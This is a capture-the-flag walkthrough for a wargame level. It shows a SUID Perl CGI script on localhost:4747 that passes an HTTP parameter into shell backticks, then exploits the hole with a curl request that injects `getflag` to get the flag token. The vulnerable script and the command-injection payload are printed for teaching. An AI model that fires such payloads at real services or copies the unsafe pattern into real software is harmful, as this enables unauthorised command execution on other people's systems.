## 🧩 Solution

### 1️⃣ List files in the home directory

Start by listing the files:

```bash id="l04a1"
ls -l
```

You should see the following SUID Perl script:

```id="l04a2"
-rwsr-sr-x 1 flag04 level04 152 Mar  5  2016 level04.pl
```

Observations:

* The script is **owned by `flag04`**
* The **SUID bit is set** (`rws`)
* It executes with **`flag04`'s privileges**
* It runs as a CGI service on `localhost:4747`

This makes it a potential privilege escalation vector.


### 2️⃣ Analyze the script source code

View the script:

```bash id="l04a3"
cat level04.pl
```

You’ll find:

```perl id="l04a4"
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
    $y = $_[0];
    print `echo $y 2>&1`;
}
x(param("x"));
```

### 🔍 What’s happening here?

* `param("x")` retrieves a user-supplied HTTP parameter.
* The value is stored in `$y`.
* The script executes:

  ```perl
  `echo $y 2>&1`
  ```
* Backticks in Perl execute shell commands.

⚠️ Since user input is inserted **directly into a shell command**, this creates a classic **command injection vulnerability**.


### 3️⃣ Exploit the vulnerability

Interact with the local CGI service using `curl`.

#### ✅ Test normal behavior

```bash id="l04a5"
curl 'http://localhost:4747/level04.pl?x=hello'
```

Output:

```id="l04a6"
hello
```

This confirms it executes `echo hello`.


#### 💥 Inject a command

Now inject a malicious payload:

```bash id="l04a7"
curl 'http://localhost:4747/level04.pl?x=`getflag`'
```

Because backticks are evaluated by the shell, this executes:

```bash
getflag
```

Output:

```
Check flag. Here is your token : <flag_token>
```
